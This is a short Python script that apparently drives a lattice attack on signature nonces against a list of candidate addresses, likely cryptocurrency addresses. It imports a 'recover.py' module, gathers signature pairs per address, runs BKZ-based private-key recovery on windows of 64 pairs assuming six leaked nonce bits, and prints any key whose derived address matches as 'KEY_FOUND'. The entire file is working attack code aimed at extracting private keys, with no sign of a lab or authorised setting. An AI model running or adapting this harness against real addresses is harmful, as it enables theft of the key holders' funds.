import json, sys, importlib.util, random

spec = importlib.util.spec_from_file_location("rec", "recover.py")
rec = importlib.util.module_from_spec(spec)
spec.loader.exec_module(rec)

cands = json.load(open("candidates.json"))
for c in cands:
    addr = c["addr"] if isinstance(c, dict) else c
    print("=== DIAG2", addr, flush=True)
    rows = rec.collect_pairs(addr)
    pairs = [(r[0], r[1]) for r in rows]
    n = len(pairs)
    print("pairs", n, flush=True)
    m = 64
    hi = 0
    for start in range(0, max(1, n - m + 1)):
        sub = pairs[start:start + m]
        sh = sub[:]
        random.Random(113).shuffle(sh)
        res = rec.recover_private_key(sh, bits=6, lsb=True, bkz_block=30, bkz_loops=8)
        if res:
            key = res[0]
            der = rec.rawtr_address(key)
            print("WIN start=%d match=%s key=%064x" % (start, der == addr, key), flush=True)
            if der == addr:
                print("KEY_FOUND", addr, "%064x" % key, flush=True)
                hi = 1
                break
    print("done addr", addr, "found", hi, flush=True)
print("DIAG2_DONE", flush=True)
